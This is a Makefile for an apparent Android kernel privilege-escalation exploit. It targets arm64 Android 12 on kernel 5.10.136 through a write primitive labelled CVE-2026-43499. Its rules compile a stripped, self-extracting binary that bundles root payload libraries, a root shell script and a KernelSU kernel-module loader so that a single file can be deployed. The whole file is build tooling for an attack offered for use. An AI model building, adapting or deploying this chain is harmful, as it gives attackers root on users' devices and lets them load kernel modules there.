# dco-exploit build
#
# Target: arm64 Android 12 / kernel 5.10.136 (CVE-2026-43499 write primitive).
# Host: Linux or Windows Git Bash with an Android NDK (r27c or compatible).
# Override the toolchain with `make NDK=/path/to/ndk`.
#
#   make            build the single self-contained binary build/dco-exploit
#   make clean      remove build/
#
# build/dco-exploit is a SELF-CONTAINED ELF: it embeds the 43499 payloads,
# the single-run root payload, the KernelSU ko loader and helper scripts via
# assets.S/.incbin, and self-extracts them next to itself at runtime. Deploy
# ONE file; no external artifacts needed. No DirtyFrag / Magisk artifacts.

NDK ?= $(ANDROID_NDK_HOME)
ifeq ($(NDK),)
NDK := $(ANDROID_NDK_ROOT)
endif
TC  := $(NDK)/toolchains/llvm/prebuilt/linux-x86_64/bin
CC  := $(TC)/aarch64-linux-android21-clang
STRIP := $(TC)/llvm-strip

CFLAGS   := -O2 -Wall -Wextra -fno-stack-protector -fomit-frame-pointer -Isrc
LDFLAGS  := -Wl,-z,max-page-size=16384
OUT      := build

# Artifacts embedded into the final ELF via src/assets.S
EMBEDDED := assets/gl_preload.so assets/gl_preload_sigoff.so \
            assets/gl_preload_root.so assets/root_shell.sh \
            assets/kernelsu_shim_v3.ko assets/libksud.so assets/bakasu_insmod.sh

.PHONY: all clean
all: $(OUT)/dco-exploit

$(OUT):
	mkdir -p $(OUT)

# Loader that drives the 43499 payload and the single-run root chain.
$(OUT)/loader: src/loader.c | $(OUT)
	$(CC) $(CFLAGS) $< -ldl -pthread -o $@
	$(STRIP) $@

# The single self-contained exploit binary.
# assets.S incbins $(OUT)/loader plus $(EMBEDDED); all must exist before link.
$(OUT)/dco-exploit: src/main.c src/embed.c src/embed.h src/assets.S \
                    $(OUT)/loader $(EMBEDDED) | $(OUT)
	$(CC) $(CFLAGS) src/main.c src/embed.c src/assets.S \
	  $(LDFLAGS) -ldl -pthread -o $@
	$(STRIP) $@
	@echo "built $@ (self-contained, 43499-only artifacts embedded)"

clean:
	rm -rf $(OUT)
